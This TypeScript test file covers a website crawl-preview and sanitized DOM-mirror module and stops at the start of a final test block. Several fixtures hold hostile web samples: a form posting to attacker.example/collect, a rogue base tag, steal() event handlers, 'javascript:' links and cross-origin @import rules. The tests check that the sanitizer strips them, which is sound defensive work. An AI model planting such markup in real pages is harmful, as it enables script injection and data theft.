import { createServer } from 'node:http';
import { brotliCompressSync, gzipSync } from 'node:zlib';
import { createApp } from '@api/app';
import { config } from '@api/core/config';
import { llmGateway } from '@api/core/llm';
import { resetAuthRepository } from '@api/modules/auth';
import {
  AuthSessionResponseSchema,
  CrawlMirrorResponseSchema,
  CrawlPreviewPageSchema,
  type CrawlStreamEvent,
  CrawlStreamEventSchema,
} from '@app/shared';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { resetBusinessProfileRepository } from './business-profile.repository';
import {
  buildBriefFallbackPreview,
  buildSanitizedDomMirror,
  buildWebsiteFallbackPreview,
  extractCrawlPreview,
  extractSpaScriptHrefs,
  extractStylesheetHrefs,
  extractTextsFromSpaJsBundle,
} from './crawl-preview';
import {
  assertCrawlMirrorQuota,
  assertDeepSearchQuota,
  buildCrawlMirrorPage,
  CRAWL_MIRROR_MAX_PER_HOUR,
  type FetchLike,
  fetchPinnedWebsite,
  resetCrawlMirrorQuotaForTests,
  resetDeepSearchQuotaForTests,
  runAgenticCompanyDeepSearch,
  searchOpenWeb,
  setCrawlMirrorFetchForTests,
} from './deep-search';

const fixtures = vi.hoisted(() => ({ fetch: undefined as FetchLike | undefined }));
vi.mock('./deep-search', async (importOriginal) => {
  const original = await importOriginal<typeof import('./deep-search')>();
  return {
    ...original,
    runAgenticCompanyDeepSearch: (
      input: Parameters<typeof original.runAgenticCompanyDeepSearch>[0],
      options?: Parameters<typeof original.runAgenticCompanyDeepSearch>[1],
    ) =>
      original.runAgenticCompanyDeepSearch(input, {
        ...options,
        fetchImpl: options?.fetchImpl ?? fixtures.fetch,
      }),
  };
});

const SITE = 'https://sever.example/';
const HTML = `<!doctype html><html><head>
  <title>Север &amp; Склад</title>
  <script type="application/ld+json">
    {"@type":"Organization","name":"ООО Север","industry":"Складская логистика","numberOfEmployees":{"value":52}}
  </script>
  </head><body><nav><a href=/about>О компании</a><a href="/services">Услуги</a></nav>
  <h1>Складская логистика</h1><p>Работаем с <strong>Битрикс24</strong> и 1С.</p>
  <section id="services"><h2>Услуги</h2><h3>Ответственное хранение</h3></section>
  <footer><a href="mailto:info@sever.example">Почта</a><a href="/contacts">Связаться</a></footer>
  </body></html>`;

describe('crawl preview extraction', () => {
  it('returns actual headings, links, and grounded facts with stable block IDs', () => {
    const { page, evidence } = extractCrawlPreview(HTML, new URL(SITE));
    expect(CrawlPreviewPageSchema.parse(page)).toMatchObject({
      title: 'Север & Склад',
      url: SITE,
      path: '/',
      host: 'sever.example',
      status: 'ok',
    });
    expect(page.blocks).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ kind: 'nav', text: 'О компании', href: `${SITE}about` }),
        expect.objectContaining({ kind: 'hero', text: 'Складская логистика' }),
        expect.objectContaining({ kind: 'paragraph', text: 'Работаем с Битрикс24 и 1С.' }),
        expect.objectContaining({ kind: 'service', text: 'Ответственное хранение' }),
        expect.objectContaining({ kind: 'link', href: `${SITE}contacts`, label: 'Подвал' }),
      ]),
    );
    expect(new Set(evidence.map(({ fieldKey }) => fieldKey))).toEqual(
      new Set(['company', 'industry', 'services', 'software', 'scale', 'contacts']),
    );
    for (const fact of evidence) {
      expect(page.blocks.find(({ id }) => id === fact.blockId)).toMatchObject({
        text: fact.value,
        fieldKey: fact.fieldKey,
      });
    }
    expect(extractCrawlPreview(HTML, new URL(SITE)).page.blocks).toEqual(page.blocks);
    const oversized = extractCrawlPreview(
      '<p>' +
        'а'.repeat(600) +
        '</p>' +
        Array.from({ length: 100 }, (_, i) => `<p>Строка ${i}</p>`).join(''),
      new URL(SITE),
    );
    expect(oversized.page.blocks).toHaveLength(24);
    expect(oversized.page.blocks[0]?.text).toHaveLength(240);
  });

  it('suppresses active and hidden markup and only exposes HTTP(S) link data', () => {
    const html = `<script><h1>Script marker</h1></script><style>Style marker</style>
      <template><p>Hidden template</p></template><div hidden><h2>Hidden div</h2></div>
      <iframe src="https://elsewhere.example"><h1>Iframe marker</h1></iframe>
      <svg><a href="/svg">SVG marker</a></svg>
      <h1 onclick="handler()">Real &lt;em&gt; text &#x110000;</h1>
      <a href="java&#x09;script:alert(1)">Script link</a><a href="data:text/html,bad">Data link</a>
      <a href="https://guest:secret@other.example/">Credentials</a>
      <a href="/safe?one=1&amp;two=2" onclick="handler()">Useful link</a>
      <script type="application/ld+json">{"@type":{"toString":0}}</script>`;
    const snapshot = extractCrawlPreview(html, new URL(SITE));
    expect(snapshot.page.blocks.map(({ text }) => text)).toEqual([
      'Real <em> text �',
      'Useful link',
    ]);
    expect(snapshot.page.blocks.flatMap(({ href }) => (href ? [href] : []))).toEqual([
      `${SITE}safe?one=1&two=2`,
    ]);
    expect(snapshot.evidence).toEqual([]);
  });

  it('recognizes bot challenges and preserves the customer’s real brief', () => {
    expect(
      extractCrawlPreview(
        '<title>Just a moment...</title><h1>Verify you are human</h1>',
        new URL(SITE),
      ).page.status,
    ).toBe('blocked');
    const page = buildBriefFallbackPreview(
      {
        problem: 'Долго согласуем поставки',
        businessHint: 'Оптовый склад',
        document: { filename: 'Поставки.pdf', excerpt: 'Три этапа проверки' },
      },
      new URL(SITE),
    );
    expect(CrawlPreviewPageSchema.parse(page)).toMatchObject({
      protocol: 'brief',
      status: 'fallback',
      host: 'sever.example',
    });
    expect(page.blocks.map(({ text }) => text)).toEqual([
      'Ваш запрос',
      'Долго согласуем поставки',
      'Оптовый склад',
      'Поставки.pdf',
      'Три этапа проверки',
    ]);
  });

  it('renders the entered website itself (never the brief) when the host is closed', () => {
    const website = new URL('https://brand.example/about');
    const page = buildWebsiteFallbackPreview(website, {
      descriptionHint: 'Производим офисную мебель под заказ для компаний',
      snippets: ['Brand — производитель офисной мебели для бизнеса'],
      searchResults: [
        { title: 'Brand — услуги', url: 'https://brand.example/services', snippet: 'Услуги' },
      ],
      brief: {
        problem: 'Долго согласуем поставки',
        businessHint: 'Три филиала в Москве',
        document: { filename: 'Логистика.pdf', excerpt: 'Проверять остатки каждый час' },
      },
    });
    expect(CrawlPreviewPageSchema.parse(page)).toMatchObject({
      url: 'https://brand.example/about',
      path: '/about',
      host: 'brand.example',
      protocol: 'https',
      status: 'fallback',
      renderMode: 'synthesized_dom',
    });
    expect(page.title).toBe('brand.example');
    expect(page.title).not.toBe('Ваш запрос');
    expect(page.blocks.map(({ text }) => text)).not.toContain('Ваш запрос');
    expect(page.sanitizedHtml).toContain('brand.example');
    expect(page.sanitizedHtml).toContain('Сведения о бизнесе');
    expect(page.sanitizedHtml).toContain('Проверять остатки каждый час');
    expect(page.sanitizedHtml).not.toContain('Ваш запрос');
  });
});

const API = '/api/v1/business-profile/me/enrich/stream';
const MIRROR_API = '/api/v1/business-profile/me/crawl-mirror';

describe('sanitized DOM mirror', () => {
  const MIRROR_SITE = 'https://sever.example/about';
  const MIRROR_HTML = `<!doctype html><html><head>
    <base href="https://attacker.example/">
    <title>Север &amp; Склад</title>
    <meta http-equiv="Content-Security-Policy" content="default-src 'none'">
    <meta name="description" content="Складская логистика для бизнеса">
    <link rel="stylesheet" href="/assets/site.css">
    </head><body>
    <script>window.alert('script marker')</script>
    <noscript><img src="https://tracker.example/pixel.gif"></noscript>
    <iframe src="https://attacker.example/frame"></iframe>
    <h1 onclick="steal()">Складская логистика</h1>
    <p>Работаем с <strong>Битрикс24</strong> и 1С, доставляем по всей России.</p>
    <img src="/logo.png" srcset="/logo.png 1x, /logo@2x.png 2x" onerror="steal()">
    <a href="/services" onclick="steal()">Услуги</a>
    <a href="java&#x09;script:alert(1)">Плохая ссылка</a>
    <a href="data:text/html,<script>alert(1)</script>">Data ссылка</a>
    <form action="https://attacker.example/collect" method="post"><input name="q"></form>
    <style>.hero{background:url(../img/hero.png)}</style>
    </body></html>`;

  it('strips active content, handlers, CSP meta, frames and author base tags', () => {
    const { sanitizedHtml, renderMode } = buildSanitizedDomMirror(MIRROR_HTML, MIRROR_SITE);
    expect(renderMode).toBe('live_dom');
    expect(sanitizedHtml).not.toMatch(/<script/i);
    expect(sanitizedHtml).not.toMatch(/<iframe|<noscript|<object|<embed/i);
    expect(sanitizedHtml).not.toContain('script marker');
    expect(sanitizedHtml).not.toContain('tracker.example');
    expect(sanitizedHtml).not.toMatch(/\son[a-z]+\s*=/i);
    expect(sanitizedHtml).not.toContain('javascript:');
    expect(sanitizedHtml).not.toContain('attacker.example/collect');
    expect(sanitizedHtml).not.toContain('Content-Security-Policy');
    expect(sanitizedHtml).not.toContain('<base href="https://attacker.example/');
    expect(sanitizedHtml).toContain('<base href="https://sever.example/about">');
    expect(sanitizedHtml).toContain('<h1>Складская логистика</h1>');
    expect(sanitizedHtml).toContain('Плохая ссылка');
    expect(sanitizedHtml).toContain('<form>');
  });

  it('absolutizes relative assets and inline CSS against the page URL', () => {
    const { sanitizedHtml } = buildSanitizedDomMirror(MIRROR_HTML, MIRROR_SITE);
    expect(sanitizedHtml).toContain('<img src="https://sever.example/logo.png"');
    expect(sanitizedHtml).toContain(
      'srcset="https://sever.example/logo.png 1x, https://sever.example/logo@2x.png 2x"',
    );
    expect(sanitizedHtml).toContain('<a href="https://sever.example/services"');
    expect(sanitizedHtml).toContain('url(https://sever.example/img/hero.png)');
    expect(sanitizedHtml).toContain('<style data-mirror-helper>');
  });

  it('inlines external stylesheets and rewrites their relative url() against the CSS URL', async () => {
    const pageUrl = new URL('https://crawl.example/services');
    const html = `<!doctype html><html><head><title>Сервисный центр</title>
      <link rel="stylesheet" href="/assets/site.css">
      <link rel="stylesheet" href="https://cdn.crawl.example/theme.css"></head>
      <body><h1>Сервисный центр</h1><p>Ремонтируем оборудование и поставляем запчасти.</p>
      <a href="/about">О компании</a></body></html>`;
    const requested: string[] = [];
    const fetchImpl: FetchLike = async (url) => {
      const href = String(url);
      requested.push(href);
      if (href === 'https://crawl.example/assets/site.css') {
        return new Response(
          '@import url("https://attacker.example/x.css");.hero{background:url(../fonts/a.woff2)}',
          { headers: { 'content-type': 'text/css' } },
        );
      }
      if (href === 'https://cdn.crawl.example/theme.css') {
        return new Response('.mark{background:url(/img/mark.svg)}', {
          headers: { 'content-type': 'text/css' },
        });
      }
      return new Response('', { status: 404 });
    };

    const { page, evidence } = await buildCrawlMirrorPage(
      { url: pageUrl, html },
      fetchImpl,
      AbortSignal.timeout(5_000),
    );

    expect(extractStylesheetHrefs(html, pageUrl)).toEqual([
      'https://crawl.example/assets/site.css',
      'https://cdn.crawl.example/theme.css',
    ]);
    expect(requested).toEqual([
      'https://crawl.example/assets/site.css',
      'https://cdn.crawl.example/theme.css',
    ]);
    expect(page.renderMode).toBe('live_dom');
    expect(page.sanitizedHtml).toContain('<style data-mirrored-css>');
    expect(page.sanitizedHtml).toContain('url(https://crawl.example/fonts/a.woff2)');
    expect(page.sanitizedHtml).toContain('url(https://cdn.crawl.example/img/mark.svg)');
    expect(page.sanitizedHtml).not.toContain('@import');
    expect(page.sanitizedHtml).not.toContain('attacker.example');
    expect(page.sanitizedHtml).toContain('<a href="https://crawl.example/about"');
    expect(Array.isArray(evidence)).toBe(true);
    expect(CrawlPreviewPageSchema.parse(page).sanitizedHtml).toBe(page.sanitizedHtml);
  });

  it('inlines charset-qualified, preloaded and same-origin imported CSS but strips cross-origin imports', async () => {
    const pageUrl = new URL('https://styled.example/');
    const html = `<!doctype html><html><head><title>Стилизованный сайт</title>
      <link rel="stylesheet" href="/base.css">
      <link rel="preload" as="style" href="/theme.css">
      <link rel="preload" as="style" href="/base.css">
      </head><body><div class="hero"><h1>Стилизованный сайт</h1>
      <p>Проектируем и собираем офисную мебель под заказ для компаний.</p></div></body></html>`;
    const requested: string[] = [];
    const fetchImpl: FetchLike = async (url) => {
      const href = String(url);
      requested.push(href);
      if (href === 'https://styled.example/base.css') {
        return new Response(
          '@import url("https://attacker.example/evil.css");@import "fragments/typography.css";.hero{background:url(../img/hero.png)}',
          { headers: { 'content-type': 'text/css; charset=utf-8' } },
        );
      }
      if (href === 'https://styled.example/fragments/typography.css') {
        return new Response('h1{font-family:Georgia,serif;background:url(/fonts/serif.woff2)}', {
          headers: { 'content-type': 'text/css;charset=UTF-8' },
        });
      }
      if (href === 'https://styled.example/theme.css') {
        return new Response('.card{border-color:#0ea5e9}', {
          headers: { 'content-type': 'text/css' },
        });
      }
      return new Response('', { status: 404 });
    };

    const { page } = await buildCrawlMirrorPage(
      { url: pageUrl, html },
      fetchImpl,
      AbortSignal.timeout(5_000),
    );

    expect(requested).not.toContain('https://attacker.example/evil.css');
    expect(requested).toEqual(
      expect.arrayContaining([
        'https://styled.example/base.css',
        'https://styled.example/theme.css',
        'https://styled.example/fragments/typography.css',
      ]),
    );
    expect(page.renderMode).toBe('live_dom');
    expect(page.sanitizedHtml).toContain('<style data-mirrored-css>');
    expect(page.sanitizedHtml).toContain('font-family:Georgia');
    expect(page.sanitizedHtml).toContain('url(https://styled.example/fonts/serif.woff2)');
    expect(page.sanitizedHtml).toContain('.card{border-color:#0ea5e9}');
    expect(page.sanitizedHtml).toContain('url(https://styled.example/img/hero.png)');
    expect(page.sanitizedHtml).not.toContain('@import');
    expect(page.sanitizedHtml).not.toContain('attacker.example');
  });

  it('keeps the body and live DOM when inlined CSS is far bigger than the old HTML budget', async () => {
    const pageUrl = new URL('https://large.example/');
    const bigCss = `.hero{color:#111}${Array.from(
      { length: 12_000 },
      (_, index) => `.c${index}{margin:0;padding:0;border:0}`,
    ).join('')}`;
    const html = `<!doctype html><html><head><title>Крупный стиль</title>
      <link rel="stylesheet" href="/large.css"></head>
      <body><h1>Крупный стиль</h1>
      <p>Страница с очень большим инлайн-стилем должна сохранить тело и живой DOM.</p>
      </body></html>`;
    const { page } = await buildCrawlMirrorPage(
      { url: pageUrl, html },
      async () => new Response(bigCss, { headers: { 'content-type': 'text/css' } }),
      AbortSignal.timeout(5_000),
    );

    expect(page.renderMode).toBe('live_dom');
    expect(page.sanitizedHtml).toContain('<h1>Крупный стиль</h1>');
    expect(page.sanitizedHtml).toContain('Страница с очень большим инлайн-стилем');
    expect(page.sanitizedHtml).not.toContain('mirrored-dom-truncated');
    expect(page.sanitizedHtml).not.toContain('data-mirror-synthesized');
  });

  it('keeps absolute stylesheet links when a stylesheet cannot be fetched', async () => {
    const html = `<!doctype html><html><head><title>Магазин</title>
      <link rel="stylesheet" href="/missing.css"></head>
      <body><h1>Магазин стройматериалов</h1><p>Продаём кирпич, цемент и инструменты оптом.</p></body></html>`;
    const { page } = await buildCrawlMirrorPage(
      { url: new URL('https://shop.example/'), html },
      async () => new Response('', { status: 502 }),
      AbortSignal.timeout(5_000),
    );
    expect(page.sanitizedHtml).toContain(
      '<link rel="stylesheet" href="https://shop.example/missing.css">',
    );
  });

  it('keeps author <style> section CSS when inlined external CSS exceeds the old shared budget', () => {
    // Tilda Zero Block keeps every block position in a section `<style>` tag, so
    // a big framework theme must not consume the budget those tags depend on.
    const externalCss = `.t-body{color:#111}${'a'.repeat(410_000)}`;
    const sectionStyles = Array.from(
      { length: 9 },
      (_, index) =>
        `<style>#rec${100 + index} .tn-elem[data-elem-id="${index}"]{top:${index * 40}px;left:${index * 10}px}</style>`,
    ).join('');
    const html = `<!doctype html><html><head><title>Икариум</title>
      <link rel="stylesheet" href="/tilda-blocks.css"></head><body>
      <div class="t396__artboard">${sectionStyles}
      <div class="tn-elem">Мы становимся наставниками для бизнеса и запускаем пилоты.</div>
      </div></body></html>`;

    const { sanitizedHtml, renderMode } = buildSanitizedDomMirror(html, 'https://iqarium.ru/vrn', [
      externalCss,
    ]);

    expect(renderMode).toBe('live_dom');
    expect(sanitizedHtml).toContain('<style data-mirrored-css>');
    expect(sanitizedHtml.length).toBeGreaterThan(400_000);
    expect(sanitizedHtml).toContain('#rec100 .tn-elem[data-elem-id="0"]{top:0px;left:0px}');
    expect(sanitizedHtml).toContain('#rec108 .tn-elem[data-elem-id="8"]{top:320px;left:80px}');
    expect(sanitizedHtml).not.toContain('mirrored-dom-truncated');
  });

  it('normalizes async print stylesheets, dedupes duplicate links and keeps web font links', () => {
    const html = `<!doctype html><html><head><title>Икариум</title>
      <link rel="stylesheet" href="/tilda-blocks.css" media="print" onload="this.media='all'">
      <link rel="stylesheet" href="/tilda-blocks.css">
      <link rel="stylesheet" href="/late.css" media="print" onload="this.media='all'">
      <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Onest:wght@400;700&display=swap">
      </head><body><h1>Икариум</h1>
      <p>Агентство стратегических инициатив и наставничества для бизнеса.</p></body></html>`;

    const { sanitizedHtml } = buildSanitizedDomMirror(html, 'https://iqarium.ru/vrn', [
      '.t396__artboard{position:relative}',
      undefined,
      undefined,
    ]);

    expect(sanitizedHtml).not.toContain('media="print"');
    expect(sanitizedHtml).not.toContain('onload');
    expect(sanitizedHtml.match(/<style data-mirrored-css>/g)).toHaveLength(1);
    expect(sanitizedHtml).toContain('<link rel="stylesheet" href="https://iqarium.ru/late.css">');
    expect(sanitizedHtml).toContain(
      '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Onest:wght@400;700&amp;display=swap">',
    );
    // The duplicate fallback <link> for the inlined sheet is dropped entirely.
    expect(sanitizedHtml).not.toContain('tilda-blocks.css');
  });

  it('promotes lazy Tilda background URLs into background-image for non-image blocks', () => {
    const html = `<!doctype html><html><head><title>Фон</title></head><body>
      <h1>Икариум Воронеж</h1>
      <p>Пространство развития, обучение наставников и запуск образовательных программ.</p>
      <div class="tn-atom t-bgimg" data-original="https://static.tildacdn.com/tild/bg-cover.jpg" style="width:100%;height:600px"></div>
      <div class="t-bgimg" data-bg="https://static.tildacdn.com/tild/second.webp"></div>
      <div class="tn-atom" data-background="https://static.tildacdn.com/tild/third.jpg" style="background-image:url(/img/existing.png)"></div>
      <div class="tn-atom" data-bg="javascript:alert(1)"></div>
      <img data-original="https://static.tildacdn.com/tild/photo.jpg">
      </body></html>`;

    const { sanitizedHtml } = buildSanitizedDomMirror(html, 'https://iqarium.ru/vrn');

    expect(sanitizedHtml).toContain(
      'style="width:100%;height:600px;background-image:url(&quot;https://static.tildacdn.com/tild/bg-cover.jpg&quot;)"',
    );
    expect(sanitizedHtml).toContain(
      'style="background-image:url(&quot;https://static.tildacdn.com/tild/second.webp&quot;)"',
    );
    // An author background-image always wins over the lazy data attribute.
    expect(sanitizedHtml).toContain(
      'style="background-image:url(https://iqarium.ru/img/existing.png)"',
    );
    expect(sanitizedHtml).not.toMatch(/style="[^"]*javascript:/i);
    // <img> keeps the existing src promotion and gets no CSS background.
    expect(sanitizedHtml).toContain('<img src="https://static.tildacdn.com/tild/photo.jpg"');
  });

  it('synthesizes an inspectable semantic DOM from metadata for empty CSR pages', () => {
    const spa = `<!doctype html><html><head>
      <title>Север — склад и доставка</title>
      <meta name="description" content="Ответственное хранение, комплектация и доставка по России">
      <script type="application/ld+json">{"@type":"Organization","name":"ООО Север","telephone":"+7 495 000-00-00"}</script>
      </head><body><div id="root"></div><script src="/app.js"></script></body></html>`;
    const { sanitizedHtml, renderMode } = buildSanitizedDomMirror(spa, SITE);
    expect(renderMode).toBe('synthesized_dom');
    expect(sanitizedHtml).toContain('<main data-mirror-synthesized>');
    expect(sanitizedHtml).toContain('<h1>Север — склад и доставка</h1>');
    expect(sanitizedHtml).toContain(
      '<p>Ответственное хранение, комплектация и доставка по России</p>',
    );
    expect(sanitizedHtml).toContain('<table>');
    expect(sanitizedHtml).toContain('ООО Север');
    expect(sanitizedHtml).toContain('<a href="https://sever.example/"');
    expect(sanitizedHtml).not.toMatch(/<script|<div id="root"/i);
  });

  it('produces a readable brief DOM so the iframe renders the customer document', () => {
    const page = buildBriefFallbackPreview(
      {
        problem: 'Долго согласуем поставки',
        businessHint: 'Оптовый склад',
        document: { filename: 'Поставки.pdf', excerpt: 'Три этапа проверки' },
      },
      new URL(SITE),
    );
    expect(page.renderMode).toBe('brief_dom');
    expect(page.sanitizedHtml).toContain('<h1>Ваш запрос</h1>');
    expect(page.sanitizedHtml).toContain('Долго согласуем поставки');
    expect(page.sanitizedHtml).toContain('Три этапа проверки');
    expect(CrawlPreviewPageSchema.parse(page).renderMode).toBe('brief_dom');
  });
});

describe('multipage crawl route and DOM-grounded evidence', () => {
  const SITE = 'https://multi.example/';
  const htmlPage = (title: string, body: string) =>
    `<!doctype html><html><head><title>${title}</title></head><body>${body}</body></html>`;

  const MAIN_HTML = htmlPage(
    'Север Логистика',
    `<nav>
      <a href="/news">Новости</a>
      <a href="/razdel-1">Услуги</a>
      <a href="/info">Контакты</a>
      <a href="/login">Войти</a>
    </nav>
    <h1>Логистика для бизнеса</h1>
    <p>Внедряем Битрикс24 и 1С для складов.</p>`,
  );
  const SERVICES_HTML = htmlPage(
    'Наши услуги',
    '<h1>Наши услуги</h1><p>Ответственное хранение и фулфилмент для интернет-магазинов.</p>',
  );
  const CONTACTS_HTML = htmlPage(
    'Контакты',
    '<h1>Как нас найти</h1><p>Телефон +7 495 000-00-00, почта sales@multi.example, г. Москва.</p>',
  );

  it('ranks sections by Russian anchor text and streams each subpage page -> evidence in order', async () => {
    const requested: string[] = [];
    const fetchImpl: FetchLike = async (url) => {
      const href = String(url);
      requested.push(href);
      const html =
        href === SITE
          ? MAIN_HTML
          : href === `${SITE}razdel-1`
            ? SERVICES_HTML
            : href === `${SITE}info`
              ? CONTACTS_HTML
              : null;
      return html
        ? new Response(html, { headers: { 'content-type': 'text/html; charset=utf-8' } })
        : new Response('', { status: 404 });
    };

    const events: CrawlStreamEvent[] = [];
    await runAgenticCompanyDeepSearch(
      { website: SITE },
      {
        fetchImpl,
        enableNetwork: true,
        onProgress: (event) => {
          CrawlStreamEventSchema.parse(event);
          events.push(event);
        },
      },
    );

    // Section URLs carry no "about"/"services" slug: only the Russian anchor text ranks them.
    expect(requested).toContain(`${SITE}razdel-1`);
    expect(requested).toContain(`${SITE}info`);
    expect(requested).not.toContain(`${SITE}news`);
    expect(requested).not.toContain(`${SITE}login`);

    const timeline = events
      .filter((event) => event.type === 'page' || event.type === 'evidence')
      .map((event) =>
        event.type === 'page' ? `page:${event.page.path}` : `evidence:${event.evidence.pagePath}`,
      );
    // Strict order: page 1 -> its evidence -> page 2 -> its evidence -> page 3 -> ...
    expect(timeline.filter((entry) => entry.startsWith('page:'))).toEqual([
      'page:/',
      'page:/razdel-1',
      'page:/info',
    ]);
    const firstSubpage = timeline.indexOf('page:/razdel-1');
    const secondSubpage = timeline.indexOf('page:/info');
    expect(firstSubpage).toBeGreaterThan(0);
    for (const entry of timeline.slice(0, firstSubpage)) {
      expect(entry === 'page:/' || entry === 'evidence:/').toBe(true);
    }
    for (const entry of timeline.slice(firstSubpage, secondSubpage)) {
      expect(entry === 'page:/razdel-1' || entry === 'evidence:/razdel-1').toBe(true);
    }
    for (const entry of timeline.slice(secondSubpage)) {
      expect(entry === 'page:/info' || entry === 'evidence:/info').toBe(true);
    }
    expect(timeline.some((entry) => entry.startsWith('evidence:/razdel-1'))).toBe(true);
    expect(timeline.some((entry) => entry.startsWith('evidence:/info'))).toBe(true);

    const mainPage = events.find(
      (event): event is Extract<CrawlStreamEvent, { type: 'page' }> =>
        event.type === 'page' && event.page.path === '/',
    );
    if (!mainPage) throw new Error('Missing main page event');
    expect(mainPage.page.blocks.flatMap(({ href }) => (href ? [href] : []))).toEqual(
      expect.arrayContaining([`${SITE}razdel-1`, `${SITE}info`]),
    );
  });

  it('falls back to short top-level internal links when no section link is found', async () => {
    const requested: string[] = [];
    const fetchImpl: FetchLike = async (url) => {
      const href = String(url);
      requested.push(href);
      const html =
        href === SITE
          ? htmlPage(
              'Компания',
              `<nav>
                <a href="/novosti">Новости</a>
                <a href="/blog">Блог</a>
                <a href="/events">Мероприятия</a>
                <a href="/privacy">Политика конфиденциальности</a>
              </nav>
              <h1>Компания</h1><p>Производим мебель на заказ для офисов.</p>`,
            )
          : href === `${SITE}novosti` || href === `${SITE}blog`
            ? htmlPage('Компания', '<h1>Компания</h1><p>Производим мебель на заказ для офисов.</p>')
            : null;
      return html
        ? new Response(html, { headers: { 'content-type': 'text/html; charset=utf-8' } })
        : new Response('', { status: 404 });
    };
    const events: CrawlStreamEvent[] = [];
    await runAgenticCompanyDeepSearch(
      { website: SITE },
      {
        fetchImpl,
        enableNetwork: true,
        onProgress: (event) => {
          CrawlStreamEventSchema.parse(event);
          events.push(event);
        },
      },
    );

    const pagePaths = events.flatMap((event) => (event.type === 'page' ? [event.page.path] : []));
    expect(pagePaths).toEqual(['/', '/novosti', '/blog']);
    expect(requested).not.toContain(`${SITE}events`);
    expect(requested).not.toContain(`${SITE}privacy`);
  });

  it('grounds extended software, industry, contacts and scale facts in DOM blocks', () => {
    const html = htmlPage(
      'Альфа',
      `<h1>Логистика для бизнеса</h1>
      <p>Внедряем amoCRM, МойСклад и CRM.</p>
      <p>Разрабатываем Telegram-бот и API на Python.</p>
      <p>Более 500 клиентов, 10 лет на рынке, работаем 24/7 по всей России.</p>
      <p>ИНН 7701234567, г. Москва, тел. +7 495 000-00-00, sales@alfa.example</p>`,
    );
    const { page, evidence } = extractCrawlPreview(html, new URL('https://alfa.example/'));
    expect(CrawlPreviewPageSchema.parse(page)).toMatchObject({ status: 'ok' });

    for (const item of evidence) {
      expect(CrawlStreamEventSchema.parse({ type: 'evidence', evidence: item })).toBeDefined();
      expect(page.blocks.find(({ id }) => id === item.blockId)).toMatchObject({
        text: item.value,
        fieldKey: item.fieldKey,
      });
    }

    const values = (fieldKey: string) =>
      evidence.filter((item) => item.fieldKey === fieldKey).map(({ value }) => value);
    expect(values('software').join(' ')).toMatch(/amoCRM/);
    expect(values('software').join(' ')).toMatch(/МойСклад/);
    expect(values('software').join(' ')).toMatch(/CRM/);
    expect(values('software').join(' ')).toMatch(/Telegram-бот/);
    expect(values('software').join(' ')).toMatch(/Python/);
    expect(values('industry')).toEqual(['Логистика и склад']);
    expect(values('scale').join(' ')).toMatch(/Более 500 клиентов/);
    expect(values('scale').join(' ')).toMatch(/10 лет на рынке/);
    expect(values('scale').join(' ')).toMatch(/24\/7/);
    expect(values('scale').join(' ')).toMatch(/по всей России/);
    expect(values('contacts').join(' ')).toMatch(/\+7 495 000-00-00/);
    expect(values('contacts').join(' ')).toMatch(/sales@alfa\.example/);
    expect(values('contacts').join(' ')).toMatch(/ИНН 7701234567/);
    expect(values('contacts').join(' ')).toMatch(/Москва/);
  });

  it('stops a cross-host SSO bounce and opens the www entry point instead of the brief card', async () => {
    const fetchImpl: FetchLike = async (url) => {
      const href = String(url);
      if (href === 'https://brand.example/') {
        return new Response('', {
          status: 302,
          headers: { location: 'https://sso.passport.brand.example/login' },
        });
      }
      if (href === 'https://www.brand.example/') {
        return new Response(
          `<!doctype html><html><head><title>Brand — производство мебели</title></head>
          <body><h1>Brand</h1>
          <p>Производим офисную мебель под заказ: проектирование, производство и монтаж для компаний.</p>
          </body></html>`,
          { headers: { 'content-type': 'text/html; charset=utf-8' } },
        );
      }
      return new Response('', { status: 403 });
    };
    const events: CrawlStreamEvent[] = [];
    await runAgenticCompanyDeepSearch(
      { website: 'https://brand.example/' },
      {
        fetchImpl,
        enableNetwork: true,
        onProgress: (event) => events.push(CrawlStreamEventSchema.parse(event)),
      },
    );

    expect(events.some((event) => event.type === 'fallback')).toBe(false);
    const pageEvent = events.find(
      (event): event is Extract<CrawlStreamEvent, { type: 'page' }> => event.type === 'page',
    );
    if (!pageEvent) throw new Error('Missing page event');
    expect(pageEvent.page).toMatchObject({ host: 'www.brand.example', status: 'ok' });
    expect(pageEvent.page.title).not.toBe('Ваш запрос');
    expect(pageEvent.page.renderMode).toBe('live_dom');
  });

  it('crawls the official website discovered by web search when the entered host bounces to SSO', async () => {
    const officialUrl = 'https://official.brand.example/';
    const fetchImpl: FetchLike = async (url) => {
      const href = String(url);
      if (
        href === 'https://brand.example/' ||
        href === 'https://www.brand.example/' ||
        href === 'http://brand.example/'
      ) {
        return new Response('', {
          status: 302,
          headers: { location: 'https://sso.passport.brand.example/login' },
        });
      }
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response(
          `<!doctype html><html><body><ol id="b_results"><li class="b_algo">
          <h2><a href="${officialUrl}">Brand — официальный сайт</a></h2>
          <div class="b_caption"><p>Производство офисной мебели для компаний.</p></div>
          </li></ol></body></html>`,
          { headers: { 'content-type': 'text/html; charset=utf-8' } },
        );
      }
      if (href === officialUrl) {
        return new Response(
          `<!doctype html><html><head><title>Brand — официальный сайт</title></head>
          <body><h1>Brand</h1><p>Проектируем и производим офисную мебель для компаний.</p></body></html>`,
          { headers: { 'content-type': 'text/html; charset=utf-8' } },
        );
      }
      return new Response('', { status: 404 });
    };
    const events: CrawlStreamEvent[] = [];
    await runAgenticCompanyDeepSearch(
      { website: 'https://brand.example/' },
      {
        fetchImpl,
        enableNetwork: true,
        onProgress: (event) => events.push(CrawlStreamEventSchema.parse(event)),
      },
    );

    expect(events.some((event) => event.type === 'fallback')).toBe(false);
    const pageEvent = events.find(
      (event): event is Extract<CrawlStreamEvent, { type: 'page' }> => event.type === 'page',
    );
    if (!pageEvent) throw new Error('Missing page event');
    expect(pageEvent.page).toMatchObject({ host: 'official.brand.example', status: 'ok' });
    expect(pageEvent.page.title).not.toBe('Ваш запрос');
  });
});

describe('client-side SPA bundles and resilient previews', () => {
  const SPA_SITE = 'https://spa.example/';
  const SPA_TITLE = 'Акк Лаб — digital-студия';
  const SPA_HTML = `<!doctype html><html><head><title>${SPA_TITLE}</title>
    <meta name="description" content="Разработка сайтов и автоматизация продаж">
    </head><body><div id="root"></div>
    <script type="module" crossorigin src="/assets/index-123.js"></script></body></html>`;
